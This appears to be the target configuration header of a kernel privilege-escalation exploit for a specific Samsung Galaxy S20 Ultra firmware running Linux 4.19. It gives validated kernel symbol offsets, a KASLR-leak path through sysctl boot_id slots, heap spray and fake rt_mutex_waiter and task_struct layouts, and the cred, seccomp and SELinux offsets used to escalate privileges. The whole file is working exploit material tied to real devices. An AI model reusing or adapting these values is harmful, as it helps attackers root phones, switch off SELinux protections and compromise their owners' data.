#ifndef TARGET_H
#define TARGET_H

/*
 * Target: Samsung Galaxy S20 Ultra SM-G988B (z3s, Exynos 990)
 *   firmware: G988BXXSNHYB1 (SPL 2025-03-01, One UI 5.1 / Android 13)
 *   kernel  : Linux 4.19.87-27102101 (clang 8.0.8) #1 SMP PREEMPT
 *   boot hdr: ANDROID! v2, page 2048, kernel_addr 0x10008000
 *
 * Provenance - every [A] value is extracted from the target boot.img:
 *   kallsyms via vmlinux-to-elf (122,945 symbols), .rela.dyn relocation
 *   table for runtime-relocated pointers, config from device /proc/config.gz.
 *   [B] struct offsets from pahole on a build of the z3s 4.19.87 source
 *   (exynos990-KernelSU-Next-SuSFS mirror) with the exact device .config
 *   (KSU/SUSFS off; KDP_NS=n; RKP_CFP link instrumentation disabled).
 *   [C] 4.19 upstream definition (version-stable).
 *   [D] runtime-tunable, confirm via on-device logs.
 *
 * Validated (2026-12-21):
 *   - pi_lock 0x92c / pi_blocked_on 0x950 from pahole == disasm of remove_waiter
 *   - prefetch oracle (EL0): slidecheck 30/35 slots hot at link -> slide=0
 *   - ASHMEM_NAME_PREFIX_LEN 11: disasm set_name has `add x0, x19, #0xb` -> strcpy
 */

#define BUILD_VARIANT_LABEL "samsung_z3s_4.19.87_a13"
#ifndef BUILD_FINGERPRINT
#define BUILD_FINGERPRINT "samsung/z3sxeea/z3s:13/TP1A.220624.014/G988BXXSNHYB1:user/release-keys"
#endif

/* ---------------- address space ----------------
 * Device: arm64 VA39 (CONFIG_ARM64_VA_BITS=39), 4K pages, no KPTI.
 *   PAGE_OFFSET = 0xffffffc000000000 (linear map base)
 *   vmalloc/image region = [0xffffff8000000000, 0xffffffc000000000)
 *   kernel image links at 0xffffff8008080000 (KIMAGE_TEXT_BASE below)
 *   vmemmap = 0xffffffbf00000000 (VA39/4K)
 * Prefetch probe (2026-12-21): image hot at link (slide=0), PO slot hot ->
 * memstart_addr = 0x80000000.  NO /chosen/kaslr-seed in runtime DT.
 */

#define KIMAGE_TEXT_BASE 0xffffff8008080000ULL          /* [A] kallsyms _text */
#define P0_PAGE_OFFSET 0xffffffc000000000ULL             /* [C] VA39 PAGE_OFFSET */
#define P0_PHYS_OFFSET 0x80000000ULL                     /* [D] DT memory@80000000, no seed */
#define P0_KERNEL_PHYS_LOAD 0x10008000ULL               /* [D] boot.img header kernel_addr */
#define KERNELSNITCH_IDENTITY_START 0xffffff8000000000ULL
#define KERNELSNITCH_IDENTITY_END 0xffffffc000000000ULL /* [B] vmalloc+linear span */
#define DIRECT_MAP_BASE 0xffffffc000000000ULL            /* linear map base */
#define DIRECT_MAP_END 0xffffffc400000000ULL             /* [B] 16GB window */
#define VMEMMAP_START 0xffffffbf00000000ULL              /* [C] VA39 vmemmap */

#define PSELECT_WAITER_WORD_SHIFT 1                     /* [D] stack-frame tuning, confirm at runtime */

/* ---------------- round-2 adaptation switches (4.19) ---------------- */
#define CFGOPS_4_19_STYLE 1        /* configfs_read_file/write_bin_file at .read/.write (not iter) */
#define KMALLOC_419 1              /* 3 cache types (NORMAL/RECLAIM/DMA), no cg caches */
#define KMALLOC_PIPE_INDEX 10      /* legacy pipe 16-slot bufs array: 16*0x28=640B -> kmalloc-1024 */
#define KMALLOC_PIPE_OBJ_SIZE 0x400
#define KMALLOC_CACHE_TYPES 3
#define ASHMEM_NAME_PREFIX_LEN 11   /* [A] ashmem_name "dev/ashmem/" (11 bytes, disasm-verified) */
#define ASHMEM_PREFIX_COUNT 0       /* 6.x prefix arithmetic disabled on 4.19 */
#define MM_STRUCT_SZ 0x380          /* [B] slab objsize 896 (slabinfo: mm_struct 896 36 8); sizeof=888, padding 8 -> objperslab 36 (was 24 with 0x378) */

/* ---------------- symbol offsets (off = sym - KIMAGE_TEXT_BASE) ---------------- */
#define ASHMEM_MISC_FOPS_OFF 0x021d8618ULL              /* [A] ashmem_misc + 0x10 = miscdevice.fops */
#define ASHMEM_FOPS_OFF 0x01288390ULL                   /* [A] ashmem_fops */
#define ASHMEM_IOCTL_OFF 0x00c768d8ULL                  /* [A] ashmem_ioctl */
#define ASHMEM_COMPAT_IOCTL_OFF 0x00c7702cULL           /* [A] compat_ashmem_ioctl */
#define ASHMEM_MMAP_OFF 0x00c7707cULL                   /* [A] ashmem_mmap */
#define ASHMEM_OPEN_OFF 0x00c77200ULL                   /* [A] ashmem_open */
#define ASHMEM_RELEASE_OFF 0x00c77284ULL                /* [A] ashmem_release */
#define ASHMEM_SHOW_FDINFO_OFF 0x00c77308ULL            /* [A] ashmem_show_fdinfo */
#define CONFIGFS_READ_ITER_OFF 0x00291418ULL            /* [A] configfs_read_file */
#define CONFIGFS_BIN_WRITE_ITER_OFF 0x002918d0ULL       /* [A] configfs_write_bin_file */
#define COPY_SPLICE_READ_OFF 0x0022fc8cULL              /* [A] generic_file_splice_read */
#define NOOP_LLSEEK_OFF 0x001f8564ULL                   /* [A] noop_llseek */
#define INIT_TASK_OFF 0x01e4e380ULL                     /* [A] init_task */
#define INIT_UTS_NS_OFF 0x01e4e168ULL                   /* [A] init_uts_ns */
#define EMPTY_ZERO_PAGE_OFF 0x0254b000ULL               /* [A] empty_zero_page */
#define ROOT_TASK_GROUP_OFF 0x025d2b80ULL               /* [A] root_task_group */
#define SELINUX_ENFORCING_OFF 0x019b11f8ULL             /* [A] selinux_enforcing (int) */
#define SECURITY_HOOK_HEADS_OFF 0x019a7670ULL           /* [A] security_hook_heads */
#define KMALLOC_CACHES_OFF 0x019a71d0ULL                /* [A] kmalloc_caches (4.19: 3 types) */
#define ANON_PIPE_BUF_OPS_OFF 0x010c1d80ULL             /* [A] anon_pipe_buf_ops */

#define ASHMEM_MISC_FOPS (KIMAGE_TEXT_BASE + ASHMEM_MISC_FOPS_OFF)
#define ASHMEM_FOPS (KIMAGE_TEXT_BASE + ASHMEM_FOPS_OFF)
#define ASHMEM_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_IOCTL_OFF)
#define ASHMEM_COMPAT_IOCTL (KIMAGE_TEXT_BASE + ASHMEM_COMPAT_IOCTL_OFF)
#define ASHMEM_MMAP (KIMAGE_TEXT_BASE + ASHMEM_MMAP_OFF)
#define ASHMEM_OPEN (KIMAGE_TEXT_BASE + ASHMEM_OPEN_OFF)
#define ASHMEM_RELEASE (KIMAGE_TEXT_BASE + ASHMEM_RELEASE_OFF)
#define ASHMEM_SHOW_FDINFO (KIMAGE_TEXT_BASE + ASHMEM_SHOW_FDINFO_OFF)
#define CONFIGFS_READ_ITER (KIMAGE_TEXT_BASE + CONFIGFS_READ_ITER_OFF)
#define CONFIGFS_BIN_WRITE_ITER (KIMAGE_TEXT_BASE + CONFIGFS_BIN_WRITE_ITER_OFF)
#define COPY_SPLICE_READ (KIMAGE_TEXT_BASE + COPY_SPLICE_READ_OFF)
#define NOOP_LLSEEK (KIMAGE_TEXT_BASE + NOOP_LLSEEK_OFF)
#define INIT_TASK (KIMAGE_TEXT_BASE + INIT_TASK_OFF)
#define INIT_UTS_NS (KIMAGE_TEXT_BASE + INIT_UTS_NS_OFF)
#define EMPTY_ZERO_PAGE (KIMAGE_TEXT_BASE + EMPTY_ZERO_PAGE_OFF)
#define ROOT_TASK_GROUP (KIMAGE_TEXT_BASE + ROOT_TASK_GROUP_OFF)
#define SELINUX_ENFORCING (KIMAGE_TEXT_BASE + SELINUX_ENFORCING_OFF)
#define SECURITY_HOOK_HEADS (KIMAGE_TEXT_BASE + SECURITY_HOOK_HEADS_OFF)
#define KMALLOC_CACHES (KIMAGE_TEXT_BASE + KMALLOC_CACHES_OFF)
#define ANON_PIPE_BUF_OPS (KIMAGE_TEXT_BASE + ANON_PIPE_BUF_OPS_OFF)


/* prefetch-oracle anchors for slide.c (offsets from KIMAGE_TEXT_BASE) */
#define SLIDE_ORACLE_VEC_OFF 0x1000ULL      /* vectors @ +0x1800 -> page 0x1000 */
#define SLIDE_ORACLE_SCT_OFF 0x10a0000ULL   /* sys_call_table @ +0x10a0910 */
#define SLIDE_ORACLE_JIFF_OFF 0x1e26000ULL  /* jiffies @ +0x1e26980 */

/* ---------------- KASLR slide gadget (4.19 rb-gadget path) ----------------
 * random_table (link 0xffffff800a1ecb08), stride 0x40, entry boot_id #5:
 *   entry base 0xffffff800a1ecc48
 *   procname pointer   @ +0x00 -> .rodata "boot_id" 0xffffff8009855590
 *   .data slot (LEAK TARGET C) @ +0x08 -> 0xffffff800a1ecc50 -> sysctl_bootid
 *   pair (LEAK SOURCE P)       @ -0x10 -> 0xffffff800a1ecc40
 *   verified via .rela.dyn 2026-12-21 (same layout as z3q)
 * loggers 0xffffff8009ec4a90 -> nfulnl_logger 0xffffff8009ec4b70 (delta 0xe0; z3q 0xd8)
 */
#define SLIDE_NFULNL_LOGGER_OFF 0x01e44b70ULL           /* [A] */
#define SLIDE_LOGGERS_0_1_OFF 0x01e44a90ULL              /* [A] &loggers[0][0] */
#define SLIDE_READ_PAIR_OFF 0x0216cc40ULL
#define SLIDE_BOOTID_STRING_OFF 0x017d5590ULL
#define SLIDE_RANDOM_BOOT_ID_DATA_OFF 0x0216cc50ULL      /* [A] random_table boot_id .data slot */
#define SLIDE_SYSCTL_BOOTID_OFF 0x029c89e8ULL            /* [A] sysctl_bootid (.bss) */
#define SLIDE_INIT_TASK_OFF INIT_TASK_OFF
#define SLIDE_ROOT_TASK_GROUP_OFF ROOT_TASK_GROUP_OFF
#define SLIDE_WONLY_BOOTID 1                             /* [D] */

#define SLIDE_NFULNL_LOGGER_IMAGE (KIMAGE_TEXT_BASE + SLIDE_NFULNL_LOGGER_OFF)
#define SLIDE_LOGGERS_0_1_IMAGE (KIMAGE_TEXT_BASE + SLIDE_LOGGERS_0_1_OFF)
#define SLIDE_READ_PAIR_IMAGE (KIMAGE_TEXT_BASE + SLIDE_READ_PAIR_OFF)
#define SLIDE_BOOTID_STRING_IMAGE (KIMAGE_TEXT_BASE + SLIDE_BOOTID_STRING_OFF)
#define SLIDE_RANDOM_BOOT_ID_DATA_IMAGE (KIMAGE_TEXT_BASE + SLIDE_RANDOM_BOOT_ID_DATA_OFF)
#define SLIDE_INIT_TASK_IMAGE (KIMAGE_TEXT_BASE + SLIDE_INIT_TASK_OFF)
#define SLIDE_ROOT_TASK_GROUP_IMAGE (KIMAGE_TEXT_BASE + SLIDE_ROOT_TASK_GROUP_OFF)
#define SLIDE_SYSCTL_BOOTID_IMAGE (KIMAGE_TEXT_BASE + SLIDE_SYSCTL_BOOTID_OFF)

/* ---------------- slide mirror scratch ----------------
 * z3s .bss has NO page-sized hole (coverage check on build: none >= 0x1000).
 * Candidate: empty_zero_page (page-aligned .bss, always zero). It is the
 * anon ZERO_PAGE, so the fake rt_mutex write corrupts anon reads - [D].
 */
#define SLIDE_MIRROR_MODE 1
#define SLIDE_MIRROR_LOCK_OFF 0x0326e000ULL            /* [D] .bss tail gap (page 0x326d000..0x3273000, mapped, no symbols) */
#define SLIDE_MIRROR_LOCK_IMAGE (KIMAGE_TEXT_BASE + SLIDE_MIRROR_LOCK_OFF)
#define SLIDE_MIRROR_LOCK SLIDE_MIRROR_LOCK_IMAGE      /* slide=0: raw image VA */

/* ---------------- exploit-internal spray layout (target-independent) ---------------- */
#define LOCK_OFF 0x1350
#define W0_OFF 0x2220
#define FOPS_OFF 0x1000
#define SCRATCH_OFF 0x3000
#define RIGHT_OFF 0x4440
#define LEFT_OFF 0x5550
#define FAKE_TASK_OFF 0x3200

/* ---------------- rt_mutex_waiter (4.19 form, CONFIG_DEBUG_RT_MUTEXES unset) ---------------- [C] */
#define WAITER_LOCAL_OFF 0x80
#define WAITER_TREE_ENTRY_OFF 0x00
#define WAITER_PI_TREE_ENTRY_OFF 0x18
#define WAITER_TASK_OFF 0x30
#define WAITER_LOCK_OFF 0x38
#define WAITER_PRIO_OFF 0x40
#define WAITER_DEADLINE_OFF 0x48

/* fake waiter spray layout (legacy, unused in current src) */
#define FAKE_WAITER_TREE_PRIO_OFF 0x18
#define FAKE_WAITER_TREE_DEADLINE_OFF 0x20
#define FAKE_WAITER_PI_TREE_ENTRY_OFF 0x28
#define FAKE_WAITER_PI_TREE_PRIO_OFF 0x40
#define FAKE_WAITER_PI_TREE_DEADLINE_OFF 0x48
#define FAKE_WAITER_TASK_OFF 0x50
#define FAKE_WAITER_LOCK_OFF 0x58
#define FAKE_WAITER_WAKE_STATE_OFF 0x60
#define FAKE_WAITER_WW_CTX_OFF 0x68

/* ---------------- task_struct (4.19.87 z3s, pahole [B]) ----------------
 * pi_lock 0x92c / pi_blocked_on 0x950 == disasm of real kernel.
 */
#define FAKE_TASK_USAGE_OFF 0x28
#define FAKE_TASK_PRIO_OFF 0x6c
#define FAKE_TASK_NORMAL_PRIO_OFF 0x74
#define FAKE_TASK_TASK_GROUP_OFF 0x448                  /* sched_task_group (CGROUP_SCHED) */
#define FAKE_TASK_PI_LOCK_OFF 0x92c
#define FAKE_TASK_PI_WAITERS_OFF 0x938
#define FAKE_TASK_PI_TOP_TASK_OFF 0x948
#define FAKE_TASK_PI_BLOCKED_ON_OFF 0x950

#define TASK_PI_LOCK_OFF 0x92c
#define TASK_PI_WAITERS_OFF 0x938
#define TASK_PI_TOP_TASK_OFF 0x948
#define TASK_PI_BLOCKED_ON_OFF 0x950

#define MM_OWNER_OFF 0x328                               /* mm_struct.owner */
#define TASK_PID_OFF 0x6a8
#define TASK_TGID_OFF 0x6ac
#define TASK_REAL_PARENT_OFF 0x6b8
#define TASK_ATOMIC_FLAGS_OFF 0x670
#define TASK_REAL_CRED_OFF 0x850
#define TASK_CRED_OFF 0x858
#define TASK_COMM_OFF 0x860
#define TASK_TASKS_OFF 0x5a0
#define TASK_THREAD_GROUP_OFF 0x758
#define TASK_THREAD_INFO_FLAGS_OFF 0x00
#define TASK_SECCOMP_OFF 0x910

/* ---------------- configfs_buffer (4.19, fs/configfs/file.c) [B] ---------------- */
#define CFG_PAGE_OFF 16
#define CFG_NEEDS_READ_FILL_OFF 80
#define CFG_BIN_BUFFER_OFF 88
#define CFG_BIN_BUFFER_SIZE_OFF 96
#define CFG_CB_MAX_SIZE_OFF 100

/* ---------------- cred / seccomp / selinux ---------------- [C] */
#define CRED_UID_OFF 4
#define CRED_SECUREBITS_OFF 36
#define CRED_CAPS_OFF 40
#define CRED_SECURITY_OFF 120
#define SELINUX_CRED_BLOB_OFF 0
#define SELINUX_CRED_OSID_OFF 0
#define SELINUX_CRED_SID_OFF 4
#define SECCOMP_MODE_OFF 0x00
#define SECCOMP_FILTER_OFF 0x08
#define TIF_SECCOMP_BIT 11
#define PFA_NO_NEW_PRIVS_BIT 0

/* ---------------- struct page ---------------- [C] */
#define STRUCT_PAGE_SIZE 0x40
#define STRUCT_PAGE_COMPOUND_HEAD_OFF 0x08
#define STRUCT_SLAB_CACHE_OFF 0x18
#define STRUCT_PAGE_TYPE_OFF 0x30

/* ---------------- pipe_inode_info (legacy pre-4.9 layout, z3s [B]) ---------------- */
#define PIPE_BUFFER_SIZE 0x28
#define PIPE_BUFFER_SLOTS 16
#define PIPE_BUF_FLAG_CAN_MERGE 0x0   /* 4.19: anon pipe write sets flags=0 (no CAN_MERGE in 4.19) */
#define PIPE_INODE_INFO_STRUCT_SIZE 0x98
#define PIPE_INODE_INFO_SIZE 0x98
#define PIPE_NRBUFS_OFF 0x48
#define PIPE_CURBUF_OFF 0x4c
#define PIPE_BUFFERS_OFF 0x50
#define PIPE_READERS_OFF 0x54
#define PIPE_WRITERS_OFF 0x58
#define PIPE_FILES_OFF 0x5c
#define PIPE_TMP_PAGE_OFF 0x70
#define PIPE_BUFS_OFF 0x88
#define PIPE_USER_OFF 0x90

/* ---------------- file_operations (4.19) ---------------- [C] */
#define FOPS_OWNER_OFF 0x00
#define FOPS_LLSEEK_OFF 0x08
#define FOPS_READ_OFF 0x10
#define FOPS_WRITE_OFF 0x18
#define FOPS_READ_ITER_OFF 0x20
#define FOPS_WRITE_ITER_OFF 0x28
#define FOPS_IOCTL_OFF 0x48
#define FOPS_COMPAT_IOCTL_OFF 0x50
#define FOPS_MMAP_OFF 0x58
#define FOPS_OPEN_OFF 0x68
#define FOPS_RELEASE_OFF 0x78
#define FOPS_SPLICE_READ_OFF 0xc0
#define FOPS_SHOW_FDINFO_OFF 0xd8

#endif
